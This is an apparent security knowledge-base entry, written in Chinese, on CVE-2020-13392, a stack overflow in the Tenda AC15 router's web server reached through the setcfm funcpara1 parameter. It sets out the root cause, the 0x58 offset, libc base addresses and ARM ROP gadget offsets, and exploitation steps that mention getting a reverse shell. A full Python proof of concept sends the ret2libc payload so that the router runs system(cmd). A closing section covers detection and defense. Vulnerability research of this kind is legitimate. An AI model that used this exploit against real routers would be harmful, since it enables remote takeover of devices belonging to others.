---
id: binary-pwn-stack-tenda-ac15-setcfm-funcpara1-sprintf-arm-rop
title: Tenda AC15 httpd setcfm funcpara1 sprintf 栈溢出：funcname=save_list_data + 后缀 .list 补分号，偏移 0x58 ROP 调 system（CVE-2020-13392）
type: scenario
domain: binary
path: binary/pwn/stack
technique: tenda-ac15-setcfm-funcpara1-sprintf-arm-rop
tags:
- pwn
- stack-overflow
- arm
- router
- firmware
- tenda
- httpd
- rop
- ret2libc
- iot
cve:
- CVE-2020-13392
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-18'
affected_versions: Tenda AC6 V1.0 V15.03.05.19_multi_TD01、AC9 V1.0 V15.03.05.19(6318)_CN、AC9 V3.0 V15.03.06.42_multi、AC15 V1.0 V15.03.05.19_multi_TD01、AC18 V15.03.05.19(6318)_CN（原文 CVE 描述；复现固件 US_AC15V1.0BR_V15.03.05.19_multi_TD01）
verification:
  verified_by: verifier-V937
  verified_at: '2026-11-18T00:05:08+08:00'
  notes: 已对照原文及图02核对：CVE-2020-13392 与 /goform/setcfm funcpara1 sprintf 描述一致；formSetCfm→sub_4EC58、[bp-58h]、funcname=save_list_data 前置条件、sprintf .listnum/.list%d 后缀与补分号技巧、0x58 偏移与原文一致；图02断点 r0='echo hello;.list1633771874'/r3=system 证实。affected_versions 按原文 CVE 描述设备列表设置。dedup 与同批及既有 Tenda 卡为不同 CVE/接口/偏移；dup-scan 无涉及
url: /docs/binary/pwn/stack/binary-pwn-stack-tenda-ac15-setcfm-funcpara1-sprintf-arm-rop/
draft: false
kb_aliases:
- CVE-2020-13392
- formSetCfm 栈溢出
- setcfm funcpara1 溢出
- Tenda AC15 /goform/setcfm
- save_list_data 注入
---

## 一句话结论

Tenda AC15（V15.03.05.19）httpd 的 `POST /goform/setcfm` 在 `funcname=save_list_data` 时解析 `funcpara1`，`formSetCfm → sub_4EC58` 用 `sprintf(&s, "%s.listnum"/"%s.list%d", funcpara1, ...)` 把参数拼进 `[bp-58h]` 的栈缓冲区，无长度限制；0x58 字节填充后接 `pop {r3, pc}`/`mov r0, sp; blx r3` 的 ret2libc 链即可执行 `system(cmd)`（CVE-2020-13392）。由于参数后会拼接 `.list<num>` 后缀，命令末尾必须补 `;` 截断，gdb 中实际命令为 `echo hello;.list...`。

## 原理

- **入口与前置参数**：`formSetCfm` 先取 `funcname`，只有等于 `save_list_data` 才继续取 `funcpara1`/`funcpara2`，随后调用 `sub_4EC58(funcpara1, funcpara2, '~')`。因此 payload 必须带 `funcname=save_list_data`。
- **溢出点**：`sub_4EC58` 内 `char s; // [sp+11Ch] [bp-58h]`，先 `sprintf(&s, "%s.listnum", v6)`，之后 `sprintf(&s, "%s.list%d", v6, ++v11)` 继续拼接；`v6` 即 funcpara1，`%s` 无宽度限制，超过 `bp-58h` 到返回地址的 0x58 字节即覆盖 LR。
- **后缀问题**：sprintf 会在攻击者数据后追加 `.listnum`/`.list<数字>`；在 cmd 末尾加 `;`（shell 命令分隔符）即可让追加内容变成一条无害命令，`system("echo hello;.list123")` 中 `.list123` 会因找不到命令报错但不影响执行。原文 gdb 断点即显示 `r0 → 'echo hello;.list1633771874'`。
- **Gadget 与基址**：ARM32 uClibc httpd 无 PIE/Canary、NX；qemu-user libc 基址 `0xf659c000`（qemu-system `0x76dab000`），`system=base+0x5A270`，`pop {r3,pc}=+0x18298`，`mov r0,sp; blx r3=+0x40cb8`。布局 `'a'*0x58 + p32(pop_r3) + p32(system) + p32(mov_r0) + cmd + ';'` 让 r0 指向命令串并 `blx r3` 调 `system`。
- **为什么成立**：与同批 Tenda 溢出相同——无栈保护、无 PIE、libc 固定基址，NX 不影响 ret2libc；qemu 用户级调试无 ASLR，偏移可直接复用到同固件设备。

## 触发条件

- 目标为受影响 Tenda 固件（原文复现 US_AC15V1.0BR_V15.03.05.19_multi_TD01），Web 管理面可达。
- `/goform/setcfm` 可访问，PoC 携带 `Cookie: password=12345`（管理密码 cookie）。
- POST 数据同时包含 `funcname=save_list_data` 与超长 `funcpara1`；命令行末尾需要 `;` 截断 `.list` 后缀。
- 已知对应固件 libc 的 system/gadget 偏移与基址。

## 利用步骤

1. 解包固件并用 qemu-arm-static chroot 启动 httpd；需要断点验证时 `-g 9999` 配 gdb-multiarch。
2. IDA 定位 `formSetCfm` 与 `sub_4EC58`，确认 `funcname == "save_list_data"` 分支与 `sprintf(&s, "%s.list%d", ...)` 的栈布局。
3. cyclic 测偏移：返回地址前填充 0x58 字节；确认后缀 `.list<num>` 确实被追加。
4. 构造 `payload = 'a'*0x58 + p32(pop_r3) + p32(system) + p32(mov_r0_ret_r3) + cmd + ';'`，POST `funcname=save_list_data&funcpara1=<payload>`。
5. gdb 在 `blx r3` 处确认 r0 指向命令串、r3=system；替换 cmd 验证命令执行/反弹 shell。

## PoC

```python
import requests
from pwn import *

cmd = "echo hello"
libc_base = 0xf659c000          # qemu-user；qemu-system 用 0x76dab000
system = libc_base + 0x5A270
mov_r0_ret_r3 = libc_base + 0x40cb8
pop_r3 = libc_base + 0x18298

payload = 'a' * 0x58
payload += p32(pop_r3) + p32(system) + p32(mov_r0_ret_r3) + cmd + ';'

url = "http://192.168.198.140/goform/setcfm"
cookie = {"Cookie": "password=12345"}
data = {"funcname": "save_list_data", "funcpara1": payload}
requests.post(url, cookies=cookie, data=data)
```

原文 qemu 调试断点处 `r0 → 'echo hello;.list1633771874'`、`r3 = system`，证明 `system(cmd)` 被调用。

## 变体与关联

- 同批同固件 CVE：`[[binary-pwn-stack-tenda-ac15-setnetcontrollist-list-strcpy-arm-rop]]`（CVE-2020-13394）、`[[binary-pwn-stack-tenda-ac15-setspeedwan-speed-dir-sprintf-arm-rop]]`（CVE-2020-13391）、`[[binary-pwn-stack-tenda-ac15-addressnat-entrys-mitinterface-sprintf-arm-rop]]`（CVE-2020-13390）。
- 同设备其他接口栈溢出：SetFirewallCfg（CVE-2023-27021）、SetMacFilterCfg、r7webssecurityhandler。
- 变体：若无 `;` 截断，可用 `#`（看 shell 与后续拼接格式）或构造不依赖后续内容仍可执行的命令；`funcpara2` 的分隔符为 `~`，也参与 `sub_4EC58` 逻辑。
- 边界：CVE-2020-13393/13389 实为堆溢出，不能套用本模板。

## 检测与防御

- 厂商：对 `funcpara1` 做长度上限与字符白名单，改用 `snprintf`；开启 PIE/Canary；对 `funcname=save_list_data` 这类配置接口加鉴权与 CSRF 校验。
- 部署：管理面仅内网可达、强口令、升级修复固件。
- 检测：`/goform/setcfm` 出现超长 `funcpara1`、命令分隔符 `;` 与 ROP 字节序列；设备异常外连/命令执行。
